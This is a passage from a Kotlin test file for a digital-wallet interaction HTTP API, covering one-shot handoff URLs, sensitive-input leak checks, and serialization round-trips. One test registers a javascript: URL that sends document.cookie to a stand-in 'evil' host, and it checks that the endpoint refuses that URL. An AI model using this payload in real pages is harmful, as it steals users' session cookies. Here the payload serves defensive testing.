                            .replace("{walletUnitId}", "wallet")
                            .replace("{sessionId}", session.sessionId.value),
                    pathParameters =
                        mapOf(
                            "walletUnitId" to "wallet",
                            "sessionId" to session.sessionId.value,
                        ),
                    body =
                        defaultWalletInteractionJson.encodeToString(
                            ConsumeWalletInteractionHandoffRequest.serializer(),
                            ConsumeWalletInteractionHandoffRequest(ref),
                        ),
                )
            val first = endpoint.execute(request)
            assertTrue(first is Ok)
            val response = (first as Ok).value
            assertEquals(200, response.statusCode, response.body)
            val result =
                defaultWalletInteractionJson.decodeFromString(
                    ConsumeWalletInteractionHandoffResult.serializer(),
                    requireBody(response.body),
                )
            assertEquals(authorizationUrl, result.value)

            val spent = endpoint.execute(request)
            assertTrue(spent is Err, "a spent handoff must not return the URL again")
        }

    @Test
    fun consumeCompletionHandoffReturnsTheUrlOnce() =
        runTest {
            val privateStore = InMemoryWalletInteractionPrivateSessionStore()
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(privateStore)
            val engine = testEngine(authority = authority, privateStore = privateStore)
            val session =
                engine.start(
                    WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x")),
                )
            val authorizationUrl = "https://verifier.example/callback#response_code=secret%2Bvalue"
            val ref =
                authority.register(
                    session.sessionId,
                    WalletInteractionSensitiveInputPurpose.PROTOCOL_COMPLETION_HANDOFF,
                    authorizationUrl,
                )

            val endpoint =
                ConsumeWalletInteractionCompletionHandoffHttpEndpointCommandImpl(
                    TestSessionExecution,
                    ConsumeWalletInteractionCompletionHandoffCommandImpl(TestSessionExecution, engine, authority, privateStore),
                )
            val request =
                GenericHttpRequest.withTextBody(
                    method = "POST",
                    path =
                        WalletInteractionApiConstants.Paths.COMPLETION_HANDOFF
                            .replace("{walletUnitId}", "wallet")
                            .replace("{sessionId}", session.sessionId.value),
                    pathParameters =
                        mapOf(
                            "walletUnitId" to "wallet",
                            "sessionId" to session.sessionId.value,
                        ),
                    body =
                        defaultWalletInteractionJson.encodeToString(
                            ConsumeWalletInteractionHandoffRequest.serializer(),
                            ConsumeWalletInteractionHandoffRequest(ref),
                        ),
                )
            val foreignWallet = endpoint.execute(request.copy(pathParameters = request.pathParameters + ("walletUnitId" to "other-wallet")))
            assertTrue(foreignWallet is Err, "another wallet cannot spend the completion reference")
            assertEquals(authorizationUrl, authority.peek(session.sessionId, WalletInteractionSensitiveInputPurpose.PROTOCOL_COMPLETION_HANDOFF, ref))
            privateStore.put(session.sessionId, WalletInteractionPrivateSessionData("protocol-test", mapOf("private" to "retained-until-completion")))
            val first = endpoint.execute(request)
            assertTrue(first is Ok)
            val response = (first as Ok).value
            assertEquals(200, response.statusCode, response.body)
            val result =
                defaultWalletInteractionJson.decodeFromString(
                    ConsumeWalletInteractionHandoffResult.serializer(),
                    requireBody(response.body),
                )
            assertEquals(authorizationUrl, result.value)
            assertNull(privateStore.get(session.sessionId, "protocol-test"), "completion removes protocol private-session material")

            val spent = endpoint.execute(request)
            assertTrue(spent is Err, "a spent handoff must not return the URL again")
        }

    @Test
    fun consumeAuthorizationHandoffDoesNotSpendAnUnopenableUrl() =
        runTest {
            val privateStore = InMemoryWalletInteractionPrivateSessionStore()
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(privateStore)
            val engine = testEngine(authority = authority, privateStore = privateStore)
            val session =
                engine.start(
                    WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x")),
                )
            val authorizationUrl = "javascript:fetch(\"//evil/\"+document.cookie)"
            val ref =
                authority.register(
                    session.sessionId,
                    WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
                    authorizationUrl,
                )

            val endpoint =
                ConsumeWalletInteractionAuthorizationHandoffHttpEndpointCommandImpl(
                    TestSessionExecution,
                    ConsumeWalletInteractionAuthorizationHandoffCommandImpl(TestSessionExecution, engine, authority),
                )
            val request =
                GenericHttpRequest.withTextBody(
                    method = "POST",
                    path =
                        WalletInteractionApiConstants.Paths.AUTHORIZATION_HANDOFF
                            .replace("{walletUnitId}", "wallet")
                            .replace("{sessionId}", session.sessionId.value),
                    pathParameters =
                        mapOf(
                            "walletUnitId" to "wallet",
                            "sessionId" to session.sessionId.value,
                        ),
                    body =
                        defaultWalletInteractionJson.encodeToString(
                            ConsumeWalletInteractionHandoffRequest.serializer(),
                            ConsumeWalletInteractionHandoffRequest(ref),
                        ),
                )
            val first = endpoint.execute(request)
            assertTrue(first is Err)
            val second = endpoint.execute(request)
            assertTrue(second is Err, "a refused URL must not spend the one-shot; the holder can try again")
            val firstError = (first as Err).error
            val secondError = (second as Err).error
            assertEquals("wallet_interaction_authorization_handoff_unopenable", firstError.message.defaultMessage)
            assertEquals("wallet_interaction_authorization_handoff_unopenable", secondError.message.defaultMessage)
        }

    @Test
    fun sensitiveInputEndpointDoesNotEchoTheValueWhenTheBodyFailsToDecode() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)
            val secretValue = "tx-code-secret-880413"

            // A malformed body is the leak path the purpose-rejection test above cannot reach: that
            // one decodes cleanly and fails a require(), while the JSON lexer appends the offending
            // document to its own message, and here that document carries the secret.
            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.sensitiveInputsPath("wallet", session.sessionId),
                        body = """{"purpose":"OID4VCI_TRANSACTION_CODE","value":"$secretValue",}""",
                    ),
                )

            assertEquals(400, response.statusCode)
            assertTrue(!requireBody(response.body).contains(secretValue))
        }

    @Test
    fun counterpartyAssociationDecisionUsesContractDiscriminators() {
        val keepSeparate: WalletCounterpartyAssociationDecision =
            WalletCounterpartyAssociationDecision.KeepSeparate("Acme Issuer")
        val associateExisting: WalletCounterpartyAssociationDecision =
            WalletCounterpartyAssociationDecision.AssociateExisting("party-1")

        val keepSeparateJson =
            defaultWalletInteractionJson.encodeToString(WalletCounterpartyAssociationDecision.serializer(), keepSeparate)
        val associateExistingJson =
            defaultWalletInteractionJson.encodeToString(WalletCounterpartyAssociationDecision.serializer(), associateExisting)

        assertTrue(keepSeparateJson.contains("\"type\":\"keep_separate\""))
        assertTrue(associateExistingJson.contains("\"type\":\"associate_existing\""))
        assertTrue(!keepSeparateJson.contains("com.sphereon"))
        assertTrue(!associateExistingJson.contains("com.sphereon"))
        assertEquals(
            keepSeparate,
            defaultWalletInteractionJson.decodeFromString(WalletCounterpartyAssociationDecision.serializer(), keepSeparateJson),
        )
        assertEquals(
            associateExisting,
            defaultWalletInteractionJson.decodeFromString(WalletCounterpartyAssociationDecision.serializer(), associateExistingJson),
        )
    }

    @Test
    fun sseParserAcceptsStateEvents() {
        val state =
            WalletInteractionState.resolving(
                WalletInteractionSessionId("s1"),
                WalletInteractionInput("wallet", WalletEntryPoint.rawQr("qr")),
            )
        val event = WalletInteractionStateEvent(state.sessionId, state.revision, state = state)
        val frame =
            "id: 0\n" +
                "event: ${WalletInteractionApiConstants.Sse.EVENT_STATE}\n" +
                "data: ${defaultWalletInteractionJson.encodeToString(WalletInteractionStateEvent.serializer(), event)}\n"

        val parsed = WalletInteractionSseParser().parse(frame)

        assertEquals("0", parsed.id)
        assertEquals(state.sessionId, parsed.data.sessionId)
    }

    @Test
    fun frameCodecUsesUiSafeFrames() {
        val sessionId = WalletInteractionSessionId("s1")
        val frame =
            WalletInteractionClientFrame(
                type = WalletInteractionClientFrameType.DISPATCH_ACTION,
                sessionId = sessionId,
                action = WalletInteractionAction.continueFlow(),
                lastRevision = 1,
            )
        val codec = WalletInteractionFrameCodec()

        val encoded = codec.encodeClient(frame)
        val decoded = codec.decodeClient(encoded)

        assertEquals(WalletInteractionApiConstants.framePath("wallet", sessionId), "/api/wallet/interaction/v1/wallets/wallet/interactions/s1/frames")
        assertEquals(frame, decoded)
    }

    @Test
    fun serverStateFrameRoundTrips() {
        val state =
            WalletInteractionState.resolving(
                WalletInteractionSessionId("s1"),
                WalletInteractionInput("wallet", WalletEntryPoint.rawQr("qr")),
            )
        val codec = WalletInteractionFrameCodec()

        val encoded =
            codec.encodeServer(
                WalletInteractionServerFrame(
                    type = WalletInteractionServerFrameType.STATE,
                    sessionId = state.sessionId,
                    revision = state.revision,
                    state = state,
                ),
            )
        val decoded = codec.decodeServer(encoded)

        assertEquals(WalletInteractionServerFrameType.STATE, decoded.type)
        assertEquals(state, decoded.state)
    }

    private suspend fun start(adapter: TestWalletInteractionHttpAdapter): WalletInteractionSession {
        val response =
            adapter.handle(
                GenericHttpRequest.withTextBody(
                    method = "POST",
                    path = WalletInteractionApiConstants.interactionsPath("wallet"),
                    body =
                        defaultWalletInteractionJson.encodeToString(
                            StartWalletInteractionBody.serializer(),
                            StartWalletInteractionBody(WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x"))),
                        ),
                ),
            )
        assertEquals(201, response.statusCode, response.body)
        return defaultWalletInteractionJson
            .decodeFromString(
                WalletInteractionSessionEnvelope.serializer(),
                requireBody(response.body),
            ).session
    }

    private suspend fun dispatch(
        adapter: TestWalletInteractionHttpAdapter,
        sessionId: WalletInteractionSessionId,
        expectedRevision: Long?,
        idempotencyKey: String? = null,
        action: WalletInteractionAction = WalletInteractionAction.continueFlow(),
    ): GenericHttpResponse =
        adapter.handle(
            GenericHttpRequest.withTextBody(
                method = "POST",
                path = WalletInteractionApiConstants.actionsPath("wallet", sessionId),
                body =
                    defaultWalletInteractionJson.encodeToString(
                        DispatchWalletInteractionActionBody.serializer(),
                        DispatchWalletInteractionActionBody(
                            action = action,
                            expectedRevision = expectedRevision,
                            idempotencyKey = idempotencyKey,
                        ),
                    ),
            ),
        )

    private fun testEngine(
        authority: StoreBackedWalletInteractionSensitiveInputAuthority =
            StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore()),
        privateStore: InMemoryWalletInteractionPrivateSessionStore = InMemoryWalletInteractionPrivateSessionStore(),
        adapters: List<WalletInteractionProtocolAdapter> = listOf(StaticWalletInteractionProtocolAdapter.oid4vci()),
    ): DefaultWalletInteractionEngine =
        DefaultWalletInteractionEngine(
            sensitiveInputAuthority = authority,
            adapters = adapters,
            sessionIdGenerator = FixedWalletInteractionSessionIdGenerator(),
            privateSessionStore = privateStore,
            sessionStore = InMemoryWalletInteractionSessionStore(),
            // This fixture explicitly admits ordinary local interactions. Production
            // still rejects missing or ambiguous product launch authority.
            launchAuthorities = setOf(WalletInteractionLaunchAuthority { Ok(null) }),
            diagnostics = WalletInteractionDiagnostics.none,
        )

    private fun testAdapter(
        engine: DefaultWalletInteractionEngine,
        sensitiveInputAuthority: StoreBackedWalletInteractionSensitiveInputAuthority =
            StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore()),
    ): TestWalletInteractionHttpAdapter {
        val execution = TestSessionExecution
        val startCommand = StartWalletInteractionCommandImpl(execution, engine)
        val resumeCommand = ResumeWalletInteractionCommandImpl(execution, engine)
        val submitActionCommand = SubmitWalletInteractionActionCommandImpl(execution, engine)
        val cancelCommand = CancelWalletInteractionCommandImpl(execution, engine)
        val getStateCommand = GetWalletInteractionStateCommandImpl(execution, engine)
        val getEventsCommand = GetWalletInteractionEventsCommandImpl(execution, engine)
        val registerSensitiveInputCommand =
            RegisterWalletInteractionSensitiveInputCommandImpl(
                execution,
                engine,
                sensitiveInputAuthority,
            )
        val consumeAuthorizationHandoffCommand =
            ConsumeWalletInteractionAuthorizationHandoffCommandImpl(
                execution,
                engine,
                sensitiveInputAuthority,
            )
        val endpoints =
            listOf(
                StartWalletInteractionHttpEndpointCommandImpl(execution, startCommand),
                ResumeWalletInteractionHttpEndpointCommandImpl(execution, resumeCommand),
                DispatchWalletInteractionActionHttpEndpointCommandImpl(execution, submitActionCommand, getStateCommand),
                CancelWalletInteractionHttpEndpointCommandImpl(execution, cancelCommand),
                GetWalletInteractionStateHttpEndpointCommandImpl(execution, getStateCommand),
                GetWalletInteractionEventsHttpEndpointCommandImpl(execution, getEventsCommand),
                HandleWalletInteractionFrameHttpEndpointCommandImpl(
                    execution = execution,
                    resumeCommand = resumeCommand,
                    submitActionCommand = submitActionCommand,
                    cancelCommand = cancelCommand,
                    stateCommand = getStateCommand,
                ),
                RegisterWalletInteractionSensitiveInputHttpEndpointCommandImpl(execution, registerSensitiveInputCommand),
                ConsumeWalletInteractionAuthorizationHandoffHttpEndpointCommandImpl(execution, consumeAuthorizationHandoffCommand),
            )
        val registry = TestWalletEndpointCommandRegistry(endpoints)
        return TestWalletInteractionHttpAdapter(
            adapter = WalletInteractionHttpAdapter(execution = execution, endpointCommandRegistry = registry),
            registry = registry,
        )
    }
}

private class TestWalletEndpointCommandRegistry(
    commands: List<HttpEndpointCommand>,
) : HttpEndpointCommandRegistry {
    private val commandsById = commands.associateBy { it.id }

    override fun get(handlerCommandId: String): HttpEndpointCommand? = commandsById[handlerCommandId]

    override fun listHandlerCommandIds(): Set<String> = commandsById.keys

    fun commands(): Collection<HttpEndpointCommand> = commandsById.values
}

private class TestWalletInteractionHttpAdapter(
    private val adapter: WalletInteractionHttpAdapter,
    private val registry: TestWalletEndpointCommandRegistry,
) {
    suspend fun handle(request: GenericHttpRequest): GenericHttpResponse {
        val mount = adapter.describe().mount
        val relativePath = request.path.removePrefix(mount.adapterBasePath).ifEmpty { "/" }
        val relativeRequest = request.copy(path = relativePath)
        val command =
            registry.commands()
                .mapNotNull { candidate ->
                    val pattern =
                        candidate.endpoint.pathPatterns
                            .filter { relativeRequest.matches(candidate.endpoint.method.name, it) }
                            .maxByOrNull { it.length } ?: return@mapNotNull null
                    candidate to pattern
                }
                .maxByOrNull { it.second.length }
                ?.first ?: return GenericHttpResponse(404, emptyMap(), "Not found")
        val endpointPattern =
            command.endpoint.pathPatterns
                .filter { relativeRequest.matches(command.endpoint.method.name, it) }
                .maxByOrNull { it.length } ?: return GenericHttpResponse(404, emptyMap(), "Not found")
        val route =
            HttpAdapterRouteMatch(
                adapterId = adapter.id,
                method = request.method,
                originalPath = request.path,
                normalizedPath = request.path,
                matchedPathPattern = mount.adapterBasePath.trimEnd('/') + "/" + endpointPattern.trimStart('/'),
                handlerCommandId = command.id,
                tenantIdFromPath = null,
            )
        return adapter.handleResolvedRequest(route.applyTo(request), route)
    }
}

private fun requireBody(body: String?): String = requireNotNull(body)

private val TestSessionExecution: SessionExecution = TestSessionExecutionImpl()

private class TestSessionExecutionImpl : SessionExecution {
    override val sessionContext: SessionContext = NoOpSessionContext
    override val sessionContextManager: SessionContextManager
        get() = throw NotImplementedError("test")
    override val log: SessionLogService = NoOpSessionLogService(sessionContext)
    override val conf: ContextConfig = NoOpContextConfig()
}

private class NoOpSessionLogService(
    override val sessionContext: SessionContext,
) : SessionLogService {
    override val id: String = "wallet-interaction-http-test-log"
    override val isEnabled: Boolean = false
    override val scope: IdkScope = IdkScope.SESSION
    override val logManager: SessionLogManager
        get() = throw NotImplementedError("test")

    override suspend fun setConfig(config: LoggerConfig): LogService = this

    override fun executeAsync(message: LogMessage): IdkResult<Unit, IdkErrorType> = Ok(Unit)

    override fun toAsync(): AsyncLogService = throw NotImplementedError("test")
}

private class NoOpContextConfig : ContextConfig {
    override val app: AppConfigService
        get() = throw NotImplementedError("test")
    override val tenant: TenantConfigService
        get() = throw NotImplementedError("test")
    override val principal: PrincipalConfigService
        get() = throw NotImplementedError("test")

    override fun conf(level: ConfigLevel): ConfigService = throw NotImplementedError("test")
}

private class RecordingGetController(private val response: suspend (GetWalletInteractionControllerArgs) -> IdkResult<GetWalletInteractionControllerResult, IdkError>) :
    TypedServiceCommandAdapter<GetWalletInteractionControllerArgs, GetWalletInteractionControllerResult, IdkError>(
        commandId = GetWalletInteractionControllerCommand.COMMAND_ID,
        execution = TestSessionExecution,
        inputTypeToken = typeToken<GetWalletInteractionControllerArgs>(), outputTypeToken = typeToken<GetWalletInteractionControllerResult>(),
    ), GetWalletInteractionControllerCommand {
    override val commandId: String get() = GetWalletInteractionControllerCommand.COMMAND_ID
    override suspend fun doExecute(args: GetWalletInteractionControllerArgs, applyDuring: (GetWalletInteractionControllerArgs) -> GetWalletInteractionControllerArgs): IdkResult<GetWalletInteractionControllerResult, IdkError> = response(applyDuring(args))
}

private class RecordingAcquireController(private val response: suspend (AcquireWalletInteractionControllerArgs) -> IdkResult<WalletInteractionControllerLeaseResult, IdkError>) :
    TypedServiceCommandAdapter<AcquireWalletInteractionControllerArgs, WalletInteractionControllerLeaseResult, IdkError>(
        commandId = AcquireWalletInteractionControllerCommand.COMMAND_ID,
        execution = TestSessionExecution,
        inputTypeToken = typeToken<AcquireWalletInteractionControllerArgs>(), outputTypeToken = typeToken<WalletInteractionControllerLeaseResult>(),
    ), AcquireWalletInteractionControllerCommand {
    override val commandId: String get() = AcquireWalletInteractionControllerCommand.COMMAND_ID
    override suspend fun doExecute(args: AcquireWalletInteractionControllerArgs, applyDuring: (AcquireWalletInteractionControllerArgs) -> AcquireWalletInteractionControllerArgs): IdkResult<WalletInteractionControllerLeaseResult, IdkError> = response(applyDuring(args))
}

private class RecordingRenewController(private val response: suspend (RenewWalletInteractionControllerArgs) -> IdkResult<WalletInteractionControllerLeaseResult, IdkError>) :
    TypedServiceCommandAdapter<RenewWalletInteractionControllerArgs, WalletInteractionControllerLeaseResult, IdkError>(
        commandId = RenewWalletInteractionControllerCommand.COMMAND_ID,
        execution = TestSessionExecution,
        inputTypeToken = typeToken<RenewWalletInteractionControllerArgs>(), outputTypeToken = typeToken<WalletInteractionControllerLeaseResult>(),
    ), RenewWalletInteractionControllerCommand {
    override val commandId: String get() = RenewWalletInteractionControllerCommand.COMMAND_ID
    override suspend fun doExecute(args: RenewWalletInteractionControllerArgs, applyDuring: (RenewWalletInteractionControllerArgs) -> RenewWalletInteractionControllerArgs): IdkResult<WalletInteractionControllerLeaseResult, IdkError> = response(applyDuring(args))
}
